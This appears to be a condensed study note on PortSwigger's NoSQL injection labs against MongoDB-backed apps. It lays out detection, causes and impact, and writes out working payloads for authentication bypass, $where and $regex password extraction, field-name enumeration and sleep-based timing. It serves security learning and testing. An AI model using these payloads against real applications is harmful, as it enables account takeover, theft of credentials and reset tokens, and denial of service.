# PortSwigger: NoSQL injection (the methodology spine + 3 labs)

- **Vuln type / sub-variant:** syntax injection + operator injection; data extraction via server-side JS ($where) and via operators ($regex); timing-based.
- **Target type:** MongoDB-backed apps - product/category filters (URL), login/auth (JSON body), user-lookup endpoints.
- **Recon signal:** fuzz `'"`{ ;$Foo} $Foo \xYZ` -> response change/error; single `'` breaks the query, `'\''` doesn't; boolean `' && 0 && 'x` vs `' && 1 && 'x` differ.
- **Root cause:** user input concatenated into a NoSQL query (syntax) or forwarded as an object where a scalar was expected (operator), without type validation.
- **Exploitation steps:**
  1. Detect: syntax fuzz / operator probe (`{"$ne":"invalid"}`).
  2. Syntax: override with `'||'1'=='1`; null-byte `fizzy'%00` drops trailing conditions (`this.released==1`).
  3. Operator auth bypass: `{"username":{"$ne":"invalid"},"password":{"$ne":"invalid"}}` -> first user; target with `{"$in":["admin",...]}` / `{"$regex":"admin.*"}`.
  4. Extract via $where JS: `admin' && this.password[0]=='a' || 'a'=='b` char-by-char; `match(/\d/)`; field-identify `this.password!=''` vs `this.foo!=''`.
  5. Inject $where operator: `{"$where":"0"}` vs `"1"`; field names `"$where":"Object.keys(this)[0].match('^.{0}a.*')"`.
  6. Extract via $regex (no JS): `{"password":{"$regex":"^a.*"}}` char-by-char.
  7. Timing: `{"$where":"sleep(5000)"}` or a busy-loop conditional.
- **Bypasses used:** JSON nesting vs URL bracket notation (`username[$ne]=invalid`); GET->POST + Content-Type: application/json when bracket form fails; null-byte to truncate.
- **Impact:** auth bypass, data extraction (passwords/reset tokens char-by-char), field-name enumeration, DoS, server-side code execution.
- **Bounty:** n/a (labs: APPRENTICE detect + bypass-auth; PRACTITIONER extract-data + extract-unknown-fields).
- **Lesson / pattern:** two classes - syntax (break the query) and operator (supply an object). `{"$ne":""}`/`{"$gt":""}` = the NoSQL `' OR 1=1--`. WARNING: an always-true condition can cause accidental data loss if reused in an update/delete.
- **Source:**
  - Title: NoSQL injection (Web Security Academy topic + labs)
  - Author: PortSwigger
  - URL: https://portswigger.net/web-security/nosql-injection
  - Date: n/a
  - Disclosed report: none
  - Raw file: `sources/nosqli/01-portswigger-academy-topic.md`
